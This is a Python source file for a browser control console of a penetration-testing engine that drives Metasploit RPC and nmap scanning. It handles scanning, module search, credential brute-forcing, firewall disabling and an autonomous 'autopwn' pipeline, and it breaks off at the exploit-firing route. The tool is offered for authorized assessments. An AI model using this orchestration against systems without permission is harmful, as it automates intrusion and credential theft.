#!/usr/bin/env python3
# =============================================================================
# Location    automation/webgui.py
# Author      Keith Pachulski
# Company     Red Cell Security LLC
# Email       keith@redcellsecurity.org
# Website     www.redcellsecurity.org
#
# License     MIT License
#
# Purpose     Browser-based control console for the Latchkey engine, an
#             Armitage-style front end that drives the SAME scanner, Metasploit
#             RPC client, and run state the orchestrator uses. Scan a scope,
#             browse and search Metasploit modules, fire a module/payload at a
#             host by hand, brute credentials, run unauthenticated-access
#             checks, drive interactive sessions, and launch the autonomous
#             autopwn pipeline, all from a laptop or tablet over HTTP.
#
#             Pure add-on and ZERO extra dependencies: it imports and reuses
#             state.py, scanner.py, msf.py, system.py, and orchestrator.py
#             unchanged, and the HTTP layer is the Python standard library
#             (http.server), so it runs in the engine's existing venv with
#             nothing to install. The runtime bootstrap re-execs into that venv
#             exactly like orchestrator.py, gated only on the engine runtime
#             (rich, pymetasploit3), so `python3 webgui.py` just works.
#
#             Live updates are pushed with Server-Sent Events (no websocket
#             dependency); commands are ordinary POSTs. The server binds
#             127.0.0.1 by default (reach it with an SSH port-forward); bind a
#             routable address with --host and it is gated by a bearer token.
#
# SECURITY NOTICE
#             This software is intended for authorized security assessment and
#             defensive operations only. Use it exclusively on systems you own or
#             are explicitly permitted to test. Unauthorized use may violate law.
#
# DISCLAIMER
#             This software is provided "as is" without warranty of any kind. The
#             author and Red Cell Security LLC accept no liability for damage or
#             misuse arising from its operation.
# =============================================================================
"""
webgui.py - standard-library HTTP control console for the Latchkey engine.

The console is a thin, stateful adapter. It holds one AppState: the connected
MsfClient and Scanner, a shared FirewallManager and the msfrpcd lifecycle, the
current RunState (the single model the UI renders), a small job registry for
long-running actions, and the set of Server-Sent-Events subscribers. Every
mutation the UI makes goes through the same engine APIs the orchestrator uses,
so the manual path and the autopwn path produce findings in one RunState.

Threading: ThreadingHTTPServer gives each request its own thread. Long actions
(scan, fire, brute, aux, autopwn) run on background threads and report progress
through the activity feed; the browser re-reads state on each feed tick. msfrpcd
RPC calls are independent HTTP posts and safe to overlap, exactly as they do in
the orchestrator; per-session console reads/writes are serialized with a
per-session lock so two reads never interleave.
"""

from __future__ import annotations

# =============================================================================
# Runtime venv bootstrap. Identical in spirit to orchestrator.py: the engine
# runtime (rich, pymetasploit3) lives in a root-owned venv, and we re-exec under
# it so `sudo python3 webgui.py` (or even a plain `python3 webgui.py` once the
# venv exists) runs with the right interpreter. The web console adds NO new
# dependency - it serves from the standard library - so the venv the orchestrator
# already built is sufficient and nothing new is installed. The orchestrator's
# bootstrap sentinel is set here before it is ever imported, so importing
# orchestrator later never re-triggers a bootstrap or a re-exec.
# =============================================================================
import os
import subprocess
import sys

DEFAULT_VENV_DIR = "/opt/va-pt-venv"
RUNTIME_DEPS = ("rich", "pymetasploit3")
_REEXEC_SENTINEL = "VAPT_RUNTIME_BOOTSTRAPPED"


def _boot_fatal(msg):
    print(f"error: {msg}", file=sys.stderr)
    raise SystemExit(1)


def _boot_arg_value(argv, name, default):
    prefix = name + "="
    for i, a in enumerate(argv):
        if a == name and i + 1 < len(argv):
            return argv[i + 1]
        if a.startswith(prefix):
            return a[len(prefix):]
    return default


def _venv_python(venv_dir):
    return os.path.join(venv_dir, "bin", "python")


def _venv_ready(venv_python, deps):
    if not os.access(venv_python, os.X_OK):
        return False
    try:
        proc = subprocess.run([venv_python, "-c", "import " + ", ".join(deps)],
                              stdin=subprocess.DEVNULL, stdout=subprocess.DEVNULL,
                              stderr=subprocess.DEVNULL)
    except OSError:
        return False
    return proc.returncode == 0


def _build_venv(venv_dir, venv_python, deps):
    if not os.path.exists(venv_python):
        print(f"runtime: creating venv at {venv_dir} (one time)", file=sys.stderr)
        try:
            proc = subprocess.run([sys.executable, "-m", "venv", venv_dir],
                                  stdin=subprocess.DEVNULL, stdout=subprocess.PIPE,
                                  stderr=subprocess.PIPE)
        except OSError as e:
            _boot_fatal(f"could not create venv at {venv_dir}: {e}")
        if proc.returncode != 0:
            detail = (proc.stderr or proc.stdout).decode(errors="replace").strip()
            _boot_fatal(f"could not create venv at {venv_dir}: {detail}")
    print(f"runtime: installing {', '.join(deps)} into {venv_dir}", file=sys.stderr)
    try:
        proc = subprocess.run([venv_python, "-m", "pip", "install", *deps],
                              stdin=subprocess.DEVNULL)
    except OSError as e:
        _boot_fatal(f"pip not runnable: {e}")
    if proc.returncode != 0:
        _boot_fatal(f"pip install of {', '.join(deps)} into {venv_dir} failed")


def _bootstrap_runtime():
    """Re-exec under the engine venv by default. If the venv exists and can
    import the engine runtime, hand off to it (this is the common path, and it
    needs no root). Only an absent or broken venv triggers a build, which needs
    root once."""
    argv = sys.argv[1:]
    if "-h" in argv or "--help" in argv or "--no-venv" in argv:
        os.environ.setdefault(_REEXEC_SENTINEL, "1")
        return
    if os.environ.get(_REEXEC_SENTINEL):
        return
    venv_dir = _boot_arg_value(argv, "--venv-dir", DEFAULT_VENV_DIR)
    if os.path.realpath(sys.prefix) == os.path.realpath(venv_dir):
        os.environ[_REEXEC_SENTINEL] = "1"
        return
    venv_python = _venv_python(venv_dir)
    if not _venv_ready(venv_python, RUNTIME_DEPS):
        if not (hasattr(os, "geteuid") and os.geteuid() == 0):
            _boot_fatal(
                f"runtime venv at {venv_dir} is not built; re-run with sudo to "
                f"create it (one time), or pass --no-venv if {', '.join(RUNTIME_DEPS)} "
                "are already importable by this interpreter")
        _build_venv(venv_dir, venv_python, RUNTIME_DEPS)
    os.environ[_REEXEC_SENTINEL] = "1"
    print(f"runtime: handing off to {venv_python}", file=sys.stderr)
    try:
        os.execv(venv_python, [venv_python, os.path.abspath(sys.argv[0])] + sys.argv[1:])
    except OSError as e:
        _boot_fatal(f"could not re-exec under venv python: {e}")


_bootstrap_runtime()

# ---------------------------------------------------------------------------
import argparse
import json
import logging
import queue
import re
import secrets
import threading
import time
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
from urllib.parse import urlparse, parse_qs, unquote

import msf
from state import (RunState, HostState, Candidate, TERMINAL_STATES, TOOL, VERSION)
from scanner import Scanner, ScanConfig, NmapError
from msf import (MsfClient, MsfConfig, MsfUnavailable, RANK_VALUES,
                 login_module_for, _strip_type, _select_payloads, _lhost_for,
                 BRUTE_USER_SEED, BRUTE_PASS_SEED, locate_wordlist,
                 write_builtin_wordlists, _shell_read)
from system import (FirewallManager, MsfdManager, find_msfrpcd, resolve_run_as,
                    PreflightError)

logger = logging.getLogger("latchkey.web")

WEB_DIR = os.path.join(os.path.dirname(os.path.abspath(__file__)), "web")
CONFIG_FILE = ".orchestration_config"
_STATIC_TYPES = {".html": "text/html; charset=utf-8",
                 ".js": "text/javascript; charset=utf-8",
                 ".css": "text/css; charset=utf-8",
                 ".svg": "image/svg+xml", ".ico": "image/x-icon"}


# ===========================================================================
# Serialization: engine dataclasses -> JSON-safe dicts the SPA consumes.
# ===========================================================================

def _cve_dict(c):
    return {"id": c.cve_id, "cvss": c.cvss, "exploit": c.exploit, "source": c.source}


def _service_dict(s):
    return {
        "port": s.port, "protocol": s.protocol, "name": s.name,
        "product": s.product, "version": s.version, "cpe": s.cpe,
        "method": s.method, "conf": s.conf,
        "cves": [_cve_dict(c) for c in s.cves],
        "cve_count": len(s.cves),
        "exploit_cves": sum(1 for c in s.cves if c.exploit),
    }


def _candidate_dict(c):
    return {
        "module": c.module, "cve_id": c.cve_id, "rank": c.rank, "port": c.port,
        "source": c.source, "fire_status": c.fire_status,
        "fire_detail": c.fire_detail,
    }


def _session_dict(s):
    return {
        "session_id": s.session_id, "module": s.module, "payload": s.payload,
        "info": s.info, "port": s.port, "opened_at": s.opened_at,
        "proof": s.proof, "released_at": s.released_at,
    }


def _credential_dict(c):
    return {
        "service": c.service, "port": c.port, "username": c.username,
        "password": c.password, "module": c.module, "session_id": c.session_id,
        "verified": c.verified, "suspect": c.suspect,
    }


def _access_dict(a):
    return {"service": a.service, "port": a.port, "module": a.module,
            "proof": a.proof}


def host_dict(h):
    return {
        "ip": h.ip, "hostname": h.hostname, "state": h.state.value,
        "os_match": h.os_match, "arch": h.arch,
        "open_ports": len(h.services),
        "services": [_service_dict(s) for s in h.services],
        "candidates": [_candidate_dict(c) for c in h.candidates],
        "sessions": [_session_dict(s) for s in h.sessions],
        "credentials": [_credential_dict(c) for c in h.credentials],
        "access": [_access_dict(a) for a in h.access],
        "session_count": len(h.sessions),
        "credential_count": len(h.credentials),
        "access_count": len(h.access),
        "cve_count": h.cve_count,
        "exploit_cve_count": h.exploit_cve_count,
        "error": h.error, "notes": h.notes,
        "last_op": h.last_op,
        "unreachable_cause": h.unreachable_cause,
        "incomplete": h.incomplete,
        "updated_at": h.updated_at,
    }


def stats_dict(s):
    return {
        "total": s.total, "queued": s.queued, "live": s.live, "down": s.down,
        "unreachable": s.unreachable, "incomplete": s.incomplete,
        "scanning": s.scanning,
        "analyzed": s.analyzed, "attacking": s.attacking,
        "compromised": s.compromised, "clean": s.clean, "errored": s.errored,
        "completed": s.completed, "sessions": s.sessions,
        "credentials": s.credentials, "access": s.access, "cves": s.cves,
        "exploit_cves": s.exploit_cves, "active_workers": s.active_workers,
        "phase": s.phase, "mode": s.mode, "elapsed": s.elapsed,
    }


# ===========================================================================
# Application state.
# ===========================================================================

class Job:
    _seq = 0
    _seq_lock = threading.Lock()

    def __init__(self, kind, label):
        with Job._seq_lock:
            Job._seq += 1
            self.id = Job._seq
        self.kind = kind
        self.label = label
        self.state = "running"
        self.detail = ""
        self.started = time.time()
        self.finished = 0.0

    def dict(self):
        return {"id": self.id, "kind": self.kind, "label": self.label,
                "state": self.state, "detail": self.detail,
                "started": self.started, "finished": self.finished}


class AppState:
    def __init__(self, mcfg, scfg, args):
        self.mcfg = mcfg
        self.scfg = scfg
        self.args = args
        self.lock = threading.RLock()
        self.run = RunState(mode="manual", checkpoint_path=None,
                            findings_path=None)
        self.run.set_phase("idle")
        self.msf: MsfClient | None = None
        self.scanner: Scanner | None = None
        self.fw = FirewallManager()
        self.msfd: MsfdManager | None = None
        self.connected = False
        self.engine_error = ""
        self.jobs: dict[int, Job] = {}
        self._subscribers: list[queue.Queue] = []
        self._sub_lock = threading.Lock()
        self._session_locks: dict[str, threading.Lock] = {}
        self._sl_lock = threading.Lock()
        self.autopwn_orch = None
        self.autopwn_thread = None
        self._wordlists = None

    # -- activity / SSE --

    def publish(self, source, text):
        ev = {"ts": time.time(), "source": source, "text": text}
        with self._sub_lock:
            subs = list(self._subscribers)
        for q in subs:
            try:
                q.put_nowait(("activity", ev))
            except queue.Full:
                pass

    def on_activity(self, source, text):
        try:
            self.run.record_activity(source, text)
        except Exception:
            pass
        self.publish(source, text)

    def subscribe(self):
        q = queue.Queue(maxsize=1000)
        with self._sub_lock:
            self._subscribers.append(q)
        return q

    def unsubscribe(self, q):
        with self._sub_lock:
            if q in self._subscribers:
                self._subscribers.remove(q)

    def tick(self):
        with self._sub_lock:
            subs = list(self._subscribers)
        for q in subs:
            try:
                q.put_nowait(("tick", {"ts": time.time()}))
            except queue.Full:
                pass

    # -- jobs --

    def new_job(self, kind, label):
        j = Job(kind, label)
        with self.lock:
            self.jobs[j.id] = j
        self.publish(kind, f"{label}")
        self.tick()
        return j

    def finish_job(self, job, state, detail=""):
        job.state = state
        job.detail = detail
        job.finished = time.time()
        self.publish(job.kind, f"{job.label}: {detail or state}")
        self.tick()

    def jobs_list(self):
        with self.lock:
            return [j.dict() for j in sorted(self.jobs.values(),
                                             key=lambda j: j.id, reverse=True)][:60]

    # -- per-session locks --

    def session_lock(self, sid):
        with self._sl_lock:
            lk = self._session_locks.get(str(sid))
            if lk is None:
                lk = threading.Lock()
                self._session_locks[str(sid)] = lk
            return lk

    # -- engine lifecycle --

    def connect_engine(self):
        with self.lock:
            if self.connected and self.msf is not None:
                return True, "already connected"
            a = self.args
            cfgfile_pw = _read_config_password()
            if not self.mcfg.password:
                self.mcfg.password = cfgfile_pw or (
                    _ensure_config_password() if not a.no_msf_autostart else "")
            msfrpcd_path = a.msfrpcd_path
            run_as = None
            if not a.no_msf_autostart:
                found = (msfrpcd_path if msfrpcd_path != "msfrpcd"
                         else find_msfrpcd())
                if not found:
                    msg = ("msfrpcd not found; pass --msfrpcd-path or start it "
                           "yourself and use --no-msf-autostart")
                    self.engine_error = msg
                    return False, msg
                msfrpcd_path = found
                try:
                    run_as = resolve_run_as(a.msf_user)
                except PreflightError as e:
                    self.engine_error = str(e)
                    return False, str(e)
            # Bind address for msfrpcd's listener. WSL mirrored networking can't
            # reach a 127.0.0.1-only bind, so default to 0.0.0.0 there (which also
            # listens on loopback); the RPC client still connects to mcfg.host.
            bind_host = a.msf_bind
            if bind_host is None and _is_wsl():
                bind_host = "0.0.0.0"
                self.on_activity("phase", "WSL detected; binding msfrpcd to "
                                 "0.0.0.0 so loopback is reachable (mirrored-mode "
                                 "workaround)")
            self.msfd = MsfdManager(
                host=self.mcfg.host, port=self.mcfg.port,
                password=self.mcfg.password, ssl=self.mcfg.ssl,
                username=self.mcfg.username, msfrpcd_path=msfrpcd_path,
                autostart=not a.no_msf_autostart, run_as=run_as,
                bind_host=bind_host, boot_timeout=120)
            try:
                self.msfd.ensure()
            except PreflightError as e:
                # ensure() only TCP-probes the port. msfrpcd can log "MSGRPC ready"
                # and still not accept for a few more seconds on a cold boot, so a
                # probe timeout is not proof it failed. Don't hard-fail here: the
                # RPC connect below has its own retry loop and is the real
                # validator. If the daemon truly never comes up, connect() reports
                # it with a clearer (auth/SSL/unreachable) message.
                logger.warning("msfrpcd not confirmed by port probe (%s); "
                               "attempting the RPC connect anyway", e)
            self.msf = MsfClient(self.mcfg, on_activity=self.on_activity)
            try:
                self.msf.connect()
            except MsfUnavailable as e:
                self.engine_error = f"msfrpcd connect failed: {e}"
                self.msf = None
                return False, self.engine_error
            self.scanner = Scanner(self.scfg, on_activity=self.on_activity)
            self.connected = True
            self.engine_error = ""
            self.on_activity("phase", f"engine connected to msfrpcd "
                                      f"{self.mcfg.host}:{self.mcfg.port}")
            return True, "connected"

    def status_dict(self):
        fw = self.fw.status()
        msfd = self.msfd.status() if self.msfd else {}
        sessions = 0
        if self.msf is not None:
            try:
                sessions = len(self.msf.session_list())
            except Exception:
                sessions = 0
        autopwn = (self.autopwn_thread is not None
                   and self.autopwn_thread.is_alive())
        return {
            "tool": TOOL, "version": VERSION,
            "connected": self.connected,
            "engine_error": self.engine_error,
            "msf": {"host": self.mcfg.host, "port": self.mcfg.port,
                    "live_sessions": sessions},
            "firewall": fw, "msfd": msfd,
            "autopwn_running": autopwn,
            "stats": stats_dict(self.run.stats()),
        }

    def resolve_wordlists(self):
        if self._wordlists is not None:
            return self._wordlists
        u = locate_wordlist(BRUTE_USER_SEED)
        p = locate_wordlist(BRUTE_PASS_SEED)
        self._wordlists = (u, p) if (u and p) else write_builtin_wordlists()
        return self._wordlists


APP = None   # set in main()
_TOKEN = ""


# ===========================================================================
# Config-file password helpers (shared 0600 .orchestration_config).
# ===========================================================================

def _read_config_password():
    try:
        with open(CONFIG_FILE) as f:
            pw = json.load(f).get("msf_rpc_password", "")
        return pw if isinstance(pw, str) else ""
    except (OSError, ValueError):
        return ""


def _ensure_config_password():
    pw = _read_config_password()
    if pw:
        return pw
    pw = secrets.token_urlsafe(32)
    try:
        with open(CONFIG_FILE) as f:
            data = json.load(f)
    except (OSError, ValueError):
        data = {}
    data["msf_rpc_password"] = pw
    data.setdefault("version", 1)
    try:
        import tempfile
        d = os.path.dirname(os.path.abspath(CONFIG_FILE)) or "."
        fd, tmp = tempfile.mkstemp(prefix=".orch_", dir=d)
        os.fchmod(fd, 0o600)
        with os.fdopen(fd, "w") as f:
            f.write(json.dumps(data, indent=2) + "\n")
        os.replace(tmp, CONFIG_FILE)
    except OSError as e:
        logger.warning("could not persist msfrpcd password: %s", e)
    return pw


# ===========================================================================
# Minimal stdlib HTTP framework: a route table, a Req wrapper, and response
# helpers. Handlers return ("json", status, obj), ("text", status, body, ctype),
# or ("sse",) / ("raw",) after writing the response themselves.
# ===========================================================================

_ROUTES = []   # (method, compiled_regex, fn)


def route(method, pattern):
    rx = re.compile("^" + pattern + "$")

    def deco(fn):
        _ROUTES.append((method, rx, fn))
        return fn
    return deco


class Req:
    def __init__(self, handler, method, path, query, body, cookies):
        self.h = handler
        self.method = method
        self.path = path
        self.query = query
        self._body = body
        self.cookies = cookies

    def json(self):
        if not self._body:
            return {}
        try:
            return json.loads(self._body.decode("utf-8"))
        except Exception:
            return {}

    def arg(self, key, default=None):
        v = self.query.get(key)
        return v[0] if v else default


def _check_token(req):
    if not _TOKEN:
        return True
    # Any of header, cookie, or query may carry it - check each independently so
    # a stale cookie from a prior run (the token is regenerated each launch)
    # never masks a valid ?token in the URL.
    for tok in (req.h.headers.get("X-Latchkey-Token"),
                req.cookies.get("lk_token"),
                req.arg("token")):
        if tok == _TOKEN:
            return True
    return False


def JSON(obj, status=200):
    return ("json", status, obj)


def TEXT(body, status=200, ctype="text/plain; charset=utf-8"):
    return ("text", status, body, ctype)


class Handler(BaseHTTPRequestHandler):
    server_version = "Latchkey/1.0"
    protocol_version = "HTTP/1.1"

    def log_message(self, fmt, *a):
        logger.debug("%s - " + fmt, self.address_string(), *a)

    def _parse(self):
        u = urlparse(self.path)
        path = unquote(u.path)
        query = parse_qs(u.query)
        length = int(self.headers.get("Content-Length") or 0)
        body = self.rfile.read(length) if length else b""
        cookies = {}
        raw = self.headers.get("Cookie", "")
        for part in raw.split(";"):
            if "=" in part:
                k, _, v = part.strip().partition("=")
                cookies[k] = v
        return Req(self, self.method_, path, query, body, cookies)

    def _route(self, req):
        for method, rx, fn in _ROUTES:
            if method != req.method:
                continue
            m = rx.match(req.path)
            if m:
                return fn, m.groupdict()
        return None, None

    def _dispatch(self, method):
        self.method_ = method
        try:
            req = self._parse()
        except Exception as e:
            self._write_text(400, f"bad request: {e}")
            return
        # token gate: everything except GET / (which handles its own token) and
        # /static/* (public assets - css/js - that must load before the app can
        # present the token cookie; they expose nothing sensitive).
        if (req.path != "/" and not req.path.startswith("/static/")
                and not _check_token(req)):
            self._write_text(401, "401 - token required")
            return
        fn, params = self._route(req)
        if fn is None:
            self._write_text(404, "404 not found")
            return
        try:
            result = fn(req, **params)
        except Exception as e:
            logger.exception("handler error %s %s", method, req.path)
            self._write_json(500, {"error": str(e)})
            return
        if result is None:
            return                       # handler wrote the response itself (SSE/raw)
        kind = result[0]
        if kind == "json":
            self._write_json(result[1], result[2])
        elif kind == "text":
            self._write_text(result[1], result[2], result[3])

    def do_GET(self):
        self._dispatch("GET")

    def do_POST(self):
        self._dispatch("POST")

    # -- response writers --

    def _write_json(self, status, obj, extra_headers=None):
        body = json.dumps(obj).encode("utf-8")
        self.send_response(status)
        self.send_header("Content-Type", "application/json")
        self.send_header("Content-Length", str(len(body)))
        self.send_header("Cache-Control", "no-store")
        for k, v in (extra_headers or {}).items():
            self.send_header(k, v)
        self.end_headers()
        try:
            self.wfile.write(body)
        except (BrokenPipeError, ConnectionResetError):
            pass

    def _write_text(self, status, body, ctype="text/plain; charset=utf-8",
                    extra_headers=None):
        if isinstance(body, str):
            body = body.encode("utf-8")
        self.send_response(status)
        self.send_header("Content-Type", ctype)
        self.send_header("Content-Length", str(len(body)))
        self.send_header("Cache-Control", "no-store")
        for k, v in (extra_headers or {}).items():
            self.send_header(k, v)
        self.end_headers()
        try:
            self.wfile.write(body)
        except (BrokenPipeError, ConnectionResetError):
            pass


# ===========================================================================
# Routes - static + UI
# ===========================================================================

@route("GET", r"/")
def r_index(req):
    if not _check_token(req):
        return TEXT("401 - token required. Open the URL printed at startup "
                    "(it carries ?token=...).", 401)
    # Plant/refresh the cookie whenever the URL carried a valid token, so the
    # app's same-origin fetch and EventSource calls authenticate without the
    # token living in every request URL. This runs even when the query token
    # already satisfied the check above - that is the common first-load case.
    set_cookie = None
    if _TOKEN and req.arg("token") == _TOKEN:
        set_cookie = f"lk_token={_TOKEN}; HttpOnly; SameSite=Lax; Path=/"
    try:
        with open(os.path.join(WEB_DIR, "index.html"), "rb") as f:
            body = f.read()
    except OSError:
        return TEXT("index.html missing", 500)
    extra = {"Set-Cookie": set_cookie} if set_cookie else None
    req.h._write_text(200, body, "text/html; charset=utf-8", extra_headers=extra)
    return None


@route("GET", r"/static/(?P<fn>[A-Za-z0-9_.\-]+)")
def r_static(req, fn):
    path = os.path.join(WEB_DIR, fn)
    if not os.path.isfile(path) or os.path.dirname(os.path.abspath(path)) != WEB_DIR:
        return TEXT("not found", 404)
    ext = os.path.splitext(fn)[1].lower()
    try:
        with open(path, "rb") as f:
            body = f.read()
    except OSError:
        return TEXT("not found", 404)
    return TEXT(body, 200, _STATIC_TYPES.get(ext, "application/octet-stream"))


# ===========================================================================
# Routes - read
# ===========================================================================

@route("GET", r"/api/status")
def r_status(req):
    return JSON(APP.status_dict())


@route("GET", r"/api/hosts")
def r_hosts(req):
    hosts = [host_dict(h) for h in APP.run.snapshot_hosts()]
    hosts.sort(key=lambda h: _ip_sort_key(h["ip"]))
    return JSON({"hosts": hosts, "stats": stats_dict(APP.run.stats())})


@route("GET", r"/api/jobs")
def r_jobs(req):
    return JSON({"jobs": APP.jobs_list()})


@route("GET", r"/api/activity")
def r_activity(req):
    items = [{"ts": a.ts, "source": a.source, "text": a.text}
             for a in APP.run.recent_activity(200)]
    return JSON({"activity": items})


@route("GET", r"/api/stream")
def r_stream(req):
    q = APP.subscribe()
    h = req.h
    try:
        h.send_response(200)
        h.send_header("Content-Type", "text/event-stream")
        h.send_header("Cache-Control", "no-cache")
        h.send_header("X-Accel-Buffering", "no")
        h.send_header("Connection", "keep-alive")
        h.end_headers()
        _sse_write(h, "tick", {"ts": time.time()})
        while True:
            try:
                kind, data = q.get(timeout=15)
                _sse_write(h, kind, data)
            except queue.Empty:
                _sse_write(h, "ping", {"ts": time.time()})
    except (BrokenPipeError, ConnectionResetError, OSError):
        pass
    finally:
        APP.unsubscribe(q)
    return None


def _sse_write(h, event, data):
    chunk = f"event: {event}\ndata: {json.dumps(data)}\n\n".encode("utf-8")
    h.wfile.write(chunk)
    h.wfile.flush()


# ===========================================================================
# Routes - engine lifecycle
# ===========================================================================

@route("POST", r"/api/engine/connect")
def r_engine_connect(req):
    ok, msg = APP.connect_engine()
    APP.tick()
    return JSON({"ok": ok, "message": msg, "status": APP.status_dict()})


@route("POST", r"/api/firewall/(?P<action>[a-z]+)")
def r_firewall(req, action):
    if action == "disable":
        try:
            backend = APP.fw.disable()
            APP.on_activity("phase", f"firewall disabled ({backend.value})")
        except Exception as e:
            return JSON({"ok": False, "message": str(e)}, 500)
    elif action == "restore":
        try:
            APP.fw.restore()
            APP.on_activity("phase", "firewall restored")
        except Exception as e:
            return JSON({"ok": False, "message": str(e)}, 500)
    else:
        return JSON({"error": "unknown action"}, 404)
    APP.tick()
    return JSON({"ok": True, "firewall": APP.fw.status()})


# ===========================================================================
# Routes - module search / info
# ===========================================================================

@route("GET", r"/api/modules/search")
def r_mod_search(req):
    if not _engine_ready():
        return JSON({"error": "engine not connected"}, 409)
    term = (req.arg("q") or "").strip()
    if not term:
        return JSON({"results": []})
    try:
        res = APP.msf._client.modules.search(term) or []
    except Exception as e:
        return JSON({"error": f"search failed: {e}"}, 500)
    out = []
    for e in res:
        out.append({
            "type": e.get("type", ""), "fullname": e.get("fullname", ""),
            "name": e.get("name", ""), "rank": e.get("rank", ""),
            "disclosure": e.get("disclosure_date", "") or e.get("disclosuredate", ""),
            "cve": _entry_cves(e),
        })
    order = {"exploit": 0, "auxiliary": 1, "post": 2, "payload": 3}
    out.sort(key=lambda m: (order.get(m["type"], 9), -_rank_num(m["rank"]),
                            m["fullname"]))
    return JSON({"results": out[:400], "count": len(out)})


@route("GET", r"/api/module/info")
def r_mod_info(req):
    if not _engine_ready():
        return JSON({"error": "engine not connected"}, 409)
    full = (req.arg("fullname") or "").strip()
    if not full:
        return JSON({"error": "fullname required"}, 400)
    mtype = full.split("/", 1)[0]
    if mtype not in ("exploit", "auxiliary", "post", "payload"):
        mtype = "exploit"
    ref = _strip_type(full)
    cl = APP.msf._client
    info, opts_meta = {}, {}
    try:
        info = cl.call("module.info", [mtype, ref]) or {}
    except Exception as e:
        logger.debug("module.info failed %s: %s", full, e)
    try:
        opts_meta = cl.call("module.options", [mtype, ref]) or {}
    except Exception as e:
        logger.debug("module.options failed %s: %s", full, e)
    options = []
    if isinstance(opts_meta, dict):
        for name, meta in opts_meta.items():
            if not isinstance(meta, dict):
                continue
            options.append({
                "name": name, "required": bool(meta.get("required")),
                "advanced": bool(meta.get("advanced")),
                "default": meta.get("default"), "desc": meta.get("desc", ""),
                "type": meta.get("type", ""), "enums": meta.get("enums", []),
            })
    options.sort(key=lambda o: (not o["required"], o["advanced"], o["name"]))
    payloads, targets = [], {}
    if mtype == "exploit":
        try:
            ex = cl.modules.use("exploit", ref)
            payloads = sorted(ex.payloads or [])
        except Exception as e:
            logger.debug("payload list failed %s: %s", full, e)
        raw_t = info.get("targets") if isinstance(info, dict) else None
        if isinstance(raw_t, dict):
            targets = {str(k): v for k, v in raw_t.items()}
    return JSON({
        "fullname": full, "type": mtype,
        "name": info.get("name", "") if isinstance(info, dict) else "",
        "rank": info.get("rank", "") if isinstance(info, dict) else "",
        "description": (info.get("description", "")
                        if isinstance(info, dict) else "").strip(),
        "references": _info_refs(info),
        "options": options, "payloads": payloads, "targets": targets,
    })


# ===========================================================================
# Routes - scan
# ===========================================================================

@route("POST", r"/api/scan")
def r_scan(req):
    if not _engine_ready():
        return JSON({"error": "engine not connected"}, 409)
    body = req.json()
    scope = (body.get("scope") or "").strip()
    if not scope:
        return JSON({"error": "scope required"}, 400)
    full_ports = bool(body.get("full_ports", False))
    try:
        targets = _expand_scope(scope)
    except Exception as e:
        return JSON({"error": f"bad scope: {e}"}, 400)
    if not targets:
        return JSON({"error": "scope expanded to no targets"}, 400)
    if len(targets) > 4096:
        return JSON({"error": f"scope is {len(targets)} hosts; refine to "
                              "<=4096 for the manual console"}, 400)
    job = APP.new_job("scan", f"scan {scope} ({len(targets)} host(s))")
    threading.Thread(target=_scan_worker, args=(job, targets, full_ports),
                     daemon=True).start()
    return JSON({"ok": True, "job": job.dict(), "targets": len(targets)})


def _scan_worker(job, targets, full_ports):
    run, scanner = APP.run, APP.scanner
    scanner.cfg.full_ports = full_ports
    try:
        for ip in targets:
            if not run.has_host(ip):
                run.add_host(ip)
        run.set_phase("discovery")
        APP.tick()
        results = scanner.discover(targets)
        live = []
        for ip in targets:
            dr = results.get(ip)
            st = run.get_state(ip)
            if dr is not None and dr.up:
                if dr.hostname:
                    run.set_hostname(ip, dr.hostname)
                run.set_services(ip, dr.services)
                if st == HostState.QUEUED:
                    run.transition(ip, HostState.DISCOVERED)
                live.append(ip)
            elif st == HostState.QUEUED and dr is not None and dr.timed_out:
                run.set_incomplete(ip, "discovery hit the per-host time limit")
                run.transition(ip, HostState.INCOMPLETE)
            elif st == HostState.QUEUED:
                run.transition(ip, HostState.DOWN)
        APP.tick()
        run.set_phase("scan")
        for ip in live:
            if run.get_state(ip) != HostState.DISCOVERED:
                continue
            run.transition(ip, HostState.SCANNING)
            run.set_host_op(ip, f"version/vulners scan of {ip}")
            try:
                known = [s.port for s in run.host_copy(ip).services]
                hostname, os_family, services, gap = scanner.vulners_scan(
                    ip, None if full_ports else known, known=known)
            except NmapError as e:
                run.set_error(ip, f"scan failed: {e}")
                continue
            if hostname:
                run.set_hostname(ip, hostname)
            if os_family:
                run.set_fingerprint(ip, os_match=os_family)
            if services:
                run.set_services(ip, services)
            if gap:
                run.set_incomplete(ip, gap)
            run.transition(ip, HostState.ANALYZED)
            _populate_candidates(ip)
            APP.tick()
        APP.finish_job(job, "done", f"{len(live)} live of {len(targets)}")
    except Exception as e:
        logger.exception("scan worker failed")
        APP.finish_job(job, "error", str(e))
    finally:
        run.set_phase("idle")
        APP.tick()


def _populate_candidates(ip):
    host = APP.run.host_copy(ip)
    if host is None:
        return
    cands = []
    for svc in host.services:
        try:
            cands.extend(APP.msf.candidates_for_service(svc, host.os_match))
            cands.extend(APP.msf.unauth_candidates_for_service(svc))
        except Exception as e:
            logger.debug("candidate build failed %s:%s: %s", ip, svc.port, e)
    if cands:
        APP.run.set_candidates(ip, cands)


def _populate_candidates_port(ip, port):
    """Rebuild candidates for a single service only, leaving other ports'
    candidates in place. Returns the count found for that port."""
    host = APP.run.host_copy(ip)
    if host is None:
        return 0
    svc = next((s for s in host.services if s.port == port), None)
    if svc is None:
        return 0
    newc = []
    try:
        newc.extend(APP.msf.candidates_for_service(svc, host.os_match))
        newc.extend(APP.msf.unauth_candidates_for_service(svc))
    except Exception as e:
        logger.debug("candidate build failed %s:%s: %s", ip, port, e)
    kept = [c for c in host.candidates if c.port != port]
    APP.run.set_candidates(ip, kept + newc)
    return sum(1 for c in newc)


@route("POST", r"/api/host/(?P<ip>[^/]+)/analyze")
def r_host_analyze(req, ip):
    if not _engine_ready():
        return JSON({"error": "engine not connected"}, 409)
    if not APP.run.has_host(ip):
        return JSON({"error": "unknown host"}, 404)
    port = int((req.json() or {}).get("port") or req.arg("port") or 0)
    job = APP.new_job("analyze", f"find attacks {ip}" + (f":{port}" if port else ""))

    def work():
        try:
            if port:
                n = _populate_candidates_port(ip, port)
            else:
                _populate_candidates(ip)
                n = len(APP.run.host_copy(ip).candidates)
            APP.finish_job(job, "done", f"{n} candidate(s)")
        except Exception as e:
            APP.finish_job(job, "error", str(e))
    threading.Thread(target=work, daemon=True).start()
    return JSON({"ok": True, "job": job.dict()})


# ===========================================================================
# Routes - fire
# ===========================================================================

@route("POST", r"/api/fire")
def r_fire(req):
    if not _engine_ready():
        return JSON({"error": "engine not connected"}, 409)
    body = req.json()
